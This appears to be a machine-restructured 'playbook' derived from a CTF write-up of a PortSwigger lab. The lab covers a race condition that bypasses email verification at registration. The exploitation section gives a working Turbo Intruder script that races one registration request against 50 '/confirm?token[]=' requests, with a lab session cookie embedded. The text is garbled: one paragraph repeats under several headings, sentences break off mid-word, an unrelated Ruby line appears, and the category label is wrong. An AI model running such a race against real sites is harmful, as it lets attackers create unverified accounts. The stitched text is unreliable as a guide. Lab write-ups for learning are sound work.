# Partial construction race conditions

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AB130055544D6447`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Race-Conditions/Race-Conditions-5/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Race-Conditions/Race-Conditions-5/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `csrf`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Partial construction race conditions! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Partial construction race conditions! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆

## Objective

Reproduce the documented solution for Partial construction race conditions and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

burpsuite, python

## Phases

### enumeration: Enumeration

Home page: In here, we can purchase some items. In endpoint /register, we can register a new account: We can try to register a new account: Invalid email address? Let's try another one: Ah... We need to register with @ginandjuice.shop email... That being said, the registration endpoint has implemented email verification. Burp Suite HTTP history: When we clicked the "Register" button, it'll sent a POST request to /register with POST parameter csrf, username, email and password. It's worth noting

Documented artifact:

    
    
    createRegistrationForm()

**Expected:** returned "Incorrect token: ".

### enumeration: Enumeration (command 2)

Home page: In here, we can purchase some items. In endpoint /register, we can register a new account: We can try to register a new account: Invalid email address? Let's try another one: Ah... We need to register with @ginandjuice.shop email... That being said, the registration endpoint has implemented email verification. Burp Suite HTTP history: When we clicked the "Register" button, it'll sent a POST request to /register with POST parameter csrf, username, email and password. It's worth noting

```javascript
const createRegistrationForm = () => {
    const form = document.getElementById('user-registration');

    const usernameLabel = document.createElement('label');
    usernameLabel.textContent = 'Username';
    const usernameInput = document.createElement('input');
    usernameInput.required = true;
    usernameInput.type = 'text';
    usernameInput.name = 'username';

    const emailLabel = document.createElement('label');
    emailLabel.textContent = 'Email';
    const emailInput = document.createElement('input');
    emailInput.required = true;
    emailInput.type = 'email';
    emailInput.name = 'email';

    const passwordLabel = document.createElement('label');
    passwordLabel.textContent = 'Password';
    const passwordInput = document.createElement('input');
    passwordInput.required = true;
    passwordInput.type = 'password';
    passwordInput.name = 'password';

    const button = document.createElement('button');
    button.className = 'button';
    button.type = 'submit';
    button.textContent = 'Register';

    form.appendChild(usernameLabel);
    form.appendChild(usernameInput);
    form.appendChild(emailLabel);
    form.appendChild(emailInput);
    form.appendChild(passwordLabel);
    form.appendChild(passwordInput);
    form.appendChild(button);
}

const confirmEmail = () => {
    const container = document.getElementsByClassName('confirmation')[0];

    const parts = window.location.href.split("?");
    const query = parts.length == 2 ? parts[1] : "";
    const action = query.includes('token') ? query : "";

    const form = document.createElement('form');
    form.method = 'POST';
    form.action = '/confirm?' + action;

    const button = document.createElement('button');
    button.className = 'button';
    button.type = 'submit';
    button.textContent = 'Confirm';

    form.appendChild(button);
    container.appendChild(form);
}
```

**Expected:** returned "Incorrect token: ".

### enumeration: Enumeration (command 3)

Home page: In here, we can purchase some items. In endpoint /register, we can register a new account: We can try to register a new account: Invalid email address? Let's try another one: Ah... We need to register with @ginandjuice.shop email... That being said, the registration endpoint has implemented email verification. Burp Suite HTTP history: When we clicked the "Register" button, it'll sent a POST request to /register with POST parameter csrf, username, email and password. It's worth noting

```ruby
params = {"param"=>{"key"=>nil}}
```

**Expected:** returned "Incorrect token: ".

### exploitation: Exploitation

Benchmark how the endpoint behaves under normal conditions: As expected, it respond "Incorrect token: <REDACTED_SECRET>". Sending both requests in parallel: After sending those requests bunch of times, I wasn't able to bypass the email verification. However, I noticed that the POST /confirm request is much faster than the POST /register one. Hmm... We want the new user is pending, and then send the /confirm request to bypass the email verification... To solve this problem, we can add some delay in the /conf

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2
                           )
    # replace your `phpsessionid` session cookie in here
    confirmTokenRequest = '''POST /confirm?token[]= HTTP/2
Host: 0af8006404e7115080610d59008b0008.web-security-academy.net
Cookie: phpsessionid=MwpWOoCnobr1TrUGlta4cdZpcrqzFR0A
Content-Length: 0

'''
    MIN_ATTEMPT = 1
    MAX_ATTEMPT = 20
    for usernamePrefix in range(MIN_ATTEMPT, MAX_ATTEMPT):
        currentQueue = 'queue' + str(usernamePrefix)
        # prepare 1 registration request
        engine.queue(target.req, str(usernamePrefix), gate=currentQueue)

        # prepare x number of confirm token requests
        CONFIRM_REQUEST_NUMBER = 50
        for confirmRequest in range(CONFIRM_REQUEST_NUMBER):
            engine.queue(confirmTokenRequest, gate=currentQueue)

        # send all prepared requests at the same time
        engine.openGate(currentQueue)

def handleResponse(req, interesting):
    table.add(req)
```

**Fallback:** if it doesn't work as expected.

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Race-Conditions/Race-Conditions-5/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Race-Conditions/Race-Conditions-5/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
